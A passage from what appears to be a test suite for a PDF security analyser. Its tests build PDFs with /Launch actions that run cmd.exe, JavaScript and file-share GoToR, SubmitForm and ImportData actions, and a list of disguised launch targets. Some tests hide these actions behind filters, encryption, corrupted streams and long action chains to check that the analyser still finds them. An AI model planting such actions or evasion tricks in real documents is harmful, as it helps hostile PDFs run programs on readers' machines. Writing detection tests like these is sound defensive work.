    zlib.deflateSync(Buffer.concat([...Array(Math.ceil(PAYLOAD.length / 8)).keys()].map(i => {
      const row = Buffer.alloc(9); Buffer.from(PAYLOAD).copy(row, 1, i * 8, i * 8 + 8); return row;
    })))],
  ['Flate with a bad checksum', '<< /Filter /Fl >>', (() => { const z = zlib.deflateSync(Buffer.from(PAYLOAD)); z[z.length - 1] ^= 0xFF; return z; })()],
]) {
  def(`a script behind ${name} is read`, async (analyse) => {
    atLeast(await analyse(pdf({ 1: catalog('/OpenAction 5 0 R'), 5: '<< /S /JavaScript /JS 6 0 R >>', 6: { dict, stream: data } })), 'high', /launchURL/);
  });
}

def('an unfiltered script stream holding the word endobj is read whole', async (analyse) => {
  atLeast(await analyse(pdf({ 1: catalog('/OpenAction 5 0 R'), 5: '<< /S /JavaScript /JS 6 0 R >>',
    6: { stream: 'var marker = "endobj";\n' + PAYLOAD } })), 'high', /launchURL/);
});

def('an object stream behind LZW, ASCIIHex or a damaged Flate is read', async (analyse) => {
  for (const [filter, enc] of [
    ['/LZWDecode', (b) => lzw(b)],
    ['[/AHx /Fl]', (b) => Buffer.from(zlib.deflateSync(b).toString('hex') + '>')],
    ['/FlateDecode', (b) => { const z = zlib.deflateSync(b); z[z.length - 1] ^= 0xFF; return z; }],
  ]) {
    const inner = '<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>\n<< /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >>\n';
    const hdr = `1 0 5 ${inner.indexOf('\n') + 1} `;
    const data = enc(Buffer.from(hdr + inner, 'latin1'));
    const head = Buffer.from('%PDF-1.5\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] >>\nendobj\n' +
      `7 0 obj\n<< /Type /ObjStm /N 2 /First ${hdr.length} /Filter ${filter} /Length ${data.length} >>\nstream\n`, 'latin1');
    const r = await analyse(Buffer.concat([head, data, Buffer.from('\nendstream\nendobj\ntrailer\n<< /Root 1 0 R /Size 8 >>\n%%EOF\n', 'latin1')]));
    atLeast(r, 'critical', /cmd\.exe/);
  }
});

for (const kind of ['rc4', 'aes128', 'aes256']) {
  def(`an encrypted file (${kind}, no user password) is read decrypted`, async (analyse) => {
    // The Launch sits on an annotation's page-visible event, which pdf.js
    // does not report: only the decrypted object graph sees it.
    const r = await analyse(pdf({
      1: catalog('/OpenAction 5 0 R'),
      3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R] >>',
      5: '<< /S /GoToR /F (\\\\\\\\files.example.net\\\\share\\\\doc.pdf) /D [0 /Fit] >>',
      9: '<< /Type /Annot /Subtype /Screen /Rect [0 0 10 10] /AA << /PV << /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >> >> >>',
    }, { encrypt: kind }));
    atLeast(r, 'critical', /cmd\.exe/);
    // The GoToR target, decrypted, is a row of its own.
    const unc = '\\\\files.example.net\\share\\doc.pdf';
    const values = [];
    const collect = (o) => { if (typeof o === 'string') values.push(o); else if (o && typeof o === 'object') for (const v of Object.values(o)) collect(v); };
    collect(r.raw ? r.drivers.map(d => d.split(' ')[1]) : r.root);
    assert.ok(values.some(v => v === unc), `no row for ${unc}`);
  });
}

def('an encrypted object stream is read decrypted', async (analyse) => {
  atLeast(await analyse(pdf({ 1: catalog('/OpenAction 5 0 R'), 5: `<< /S /JavaScript /JS (${PAYLOAD.replace(/[\\()]/g, '\\$&')}) >>` },
    { encrypt: 'aes256', packed: [[1, 5]] })), 'high', /launchURL/);
});

def('strings that never close do not hide the actions after them', async (analyse) => {
  const junk = Array.from({ length: 12 }, (_, i) => `${100 + i} 0 obj\n<< /Title (${'x'.repeat(200000)}\n`).join('');
  const body = '%PDF-1.7\n' + junk + '1 0 obj\n<< /Type /Catalog /OpenAction 5 0 R >>\nendobj\n5 0 obj\n<< /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >>\nendobj\n%%EOF\n';
  atLeast(await analyse(Buffer.from(body, 'latin1')), 'critical', /cmd\.exe/);
});

def('a long /Next chain and thousands of actions before it do not hide the script at its end', async (analyse) => {
  const objs = { 1: catalog('/OpenAction 10 0 R') };
  // 40 jumps, then the script; before them in the file, 6 000 linked actions.
  for (let i = 0; i < 40; i++) objs[10 + i] = `<< /S /GoTo /D [3 0 R /Fit] /Next ${11 + i} 0 R >>`;
  objs[50] = `<< /S /JavaScript /JS (${PAYLOAD.replace(/[\\()]/g, '\\$&')}) >>`;
  for (let i = 0; i < 6000; i++) objs[100 + i] = `<< /S /GoTo /D [3 0 R /Fit] /Next [${101 + i} 0 R ${100 + ((i * 7) % 6000)} 0 R] >>`;
  atLeast(await analyse(pdf(objs)), 'high', /runs when the document opens/);
});

// ── Targets ─────────────────────────────────────────────────────────────────
for (const target of ['(C:\\\\Windows\\\\System32\\\\cmd.exe.)', '(cmd.exe /c calc)', '(calc)', '(x.SettingContent-ms)', '(update.msc)', '(doc.txt:evil.exe)']) {
  def(`/Launch of ${target} runs a program and is critical`, async (analyse) => {
    atLeast(await analyse(pdf(Object.assign({ 1: catalog() }, withAnnot('Link', `<< /S /Launch /F ${target} >>`)))), 'critical');
  });
}

def('/Launch of a document on a file share is high', async (analyse) => {
  atLeast(await analyse(pdf(Object.assign({ 1: catalog() },
    withAnnot('Link', '<< /S /Launch /F (\\\\\\\\files.example.net@SSL\\\\DavWWWRoot\\\\doc.pdf) >>')))), 'high', /another host/);
});

def('/SubmitForm to a file share is medium, /ImportData from one on open is high', async (analyse) => {
  exactly(await analyse(pdf(Object.assign({ 1: catalog() },
    withAnnot('Link', '<< /S /SubmitForm /F << /FS /URL /F (\\\\\\\\files.example.net\\\\s) >> >>')))), 'medium');
  atLeast(await analyse(pdf({ 1: catalog('/OpenAction 5 0 R'), 5: '<< /S /ImportData /F (\\\\\\\\files.example.net\\\\s\\\\x.fdf) >>' })), 'high');
});
